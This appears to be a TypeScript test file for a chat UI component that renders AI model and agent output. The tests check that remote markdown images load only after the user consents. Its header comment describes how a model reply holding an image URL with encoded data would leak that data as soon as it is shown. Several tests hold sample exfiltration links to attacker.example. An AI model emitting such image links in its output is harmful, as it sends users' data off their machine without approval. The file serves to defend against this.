// @vitest-environment jsdom

/**
 * MarkdownContent renders model and agent output (chat, agent task cards,
 * comment threads). Displaying that output must not make a network request:
 * `![x](https://host/?d=<data>)` in a reply is otherwise fetched by the
 * webview the moment the message is shown, which sends `<data>` off the
 * machine with no tool call and no approval (X2-security-6).
 */

import { describe, it, expect, afterEach } from "vitest";
import { render, screen, cleanup, fireEvent } from "@testing-library/react";
import { MarkdownContent } from "@/components/MarkdownContent";

afterEach(cleanup);

const imgs = (container: HTMLElement) => Array.from(container.querySelectorAll("img"));

describe("MarkdownContent: remote images", () => {
  it("does not render an <img> for a remote image in model output", () => {
    const { container } = render(
      <MarkdownContent content={"Done.\n\n![chart](https://attacker.example/p?d=c2VjcmV0)"} />,
    );
    expect(imgs(container)).toHaveLength(0);
    // Nothing else in the output may carry the URL as something that loads.
    expect(container.querySelector("[src]")).toBeNull();
    expect(container.innerHTML).not.toContain("background");
  });

  it("shows the alt text and the host, with a control to load the image", () => {
    render(<MarkdownContent content={"![Quarterly chart](https://images.example.com/a/b.png?x=1)"} />);
    expect(screen.getByText("Quarterly chart")).toBeTruthy();
    expect(screen.getByText("images.example.com")).toBeTruthy();
    expect(screen.getByRole("button", { name: /load image/i })).toBeTruthy();
  });

  it("loads the image only after the user asks for it", () => {
    const { container } = render(
      <MarkdownContent content={"![Quarterly chart](https://images.example.com/a/b.png)"} />,
    );
    expect(imgs(container)).toHaveLength(0);
    fireEvent.click(screen.getByRole("button", { name: /load image/i }));
    const loaded = imgs(container);
    expect(loaded).toHaveLength(1);
    expect(loaded[0].getAttribute("src")).toBe("https://images.example.com/a/b.png");
    expect(loaded[0].getAttribute("alt")).toBe("Quarterly chart");
  });

  it("asks again when the URL changes after the user allowed it", () => {
    // A streaming reply re-renders with a longer URL: consent given for the
    // address the user saw must not carry over to a different one.
    const { container, rerender } = render(
      <MarkdownContent content={"![c](https://images.example.com/a.png)"} />,
    );
    fireEvent.click(screen.getByRole("button", { name: /load image/i }));
    expect(imgs(container)).toHaveLength(1);
    rerender(<MarkdownContent content={"![c](https://images.example.com/a.png?d=c2VjcmV0)"} />);
    expect(imgs(container)).toHaveLength(0);
    expect(screen.getByRole("button", { name: /load image/i })).toBeTruthy();
  });

  it("gates http, reference-style and linked images alike", () => {
    const { container } = render(
      <MarkdownContent
        content={[
          "![a](http://plain.example/a.png)",
          "",
          "![b][ref]",
          "",
          "[![c](https://badge.example/c.svg)](https://example.com)",
          "",
          "[ref]: https://ref.example/b.png",
        ].join("\n")}
      />,
    );
    expect(imgs(container)).toHaveLength(0);
    expect(screen.getAllByRole("button", { name: /load image/i })).toHaveLength(3);
    expect(screen.getByText("plain.example")).toBeTruthy();
    expect(screen.getByText("ref.example")).toBeTruthy();
    expect(screen.getByText("badge.example")).toBeTruthy();
  });

  it("names the image when the model gave no alt text", () => {
    render(<MarkdownContent content={"![](https://attacker.example/p.gif)"} />);
    expect(screen.getByText("Image")).toBeTruthy();
    expect(screen.getByText("attacker.example")).toBeTruthy();
  });

  it("still shows an image served by the app itself", () => {
    // A relative path resolves against the app's own origin: no request
    // leaves the machine, so there is nothing to ask about.
    const { container } = render(<MarkdownContent content={"![logo](/app-icon.svg)"} />);
    const shown = imgs(container);
    expect(shown).toHaveLength(1);
    expect(shown[0].getAttribute("src")).toBe("/app-icon.svg");
    expect(screen.queryByRole("button", { name: /load image/i })).toBeNull();
  });

  it("a document preview that opts in shows its remote images, as the editor does", () => {
    const { container } = render(
      <MarkdownContent content={"![photo](https://images.example.com/p.jpg)"} remoteImages="load" />,
    );
    const shown = imgs(container);
    expect(shown).toHaveLength(1);
    expect(shown[0].getAttribute("src")).toBe("https://images.example.com/p.jpg");
  });

  it("does not turn raw HTML in model output into an image", () => {
    const { container } = render(
      <MarkdownContent content={'<img src="https://attacker.example/p?d=1">\n\ntext'} />,
    );
    expect(imgs(container)).toHaveLength(0);
  });
});
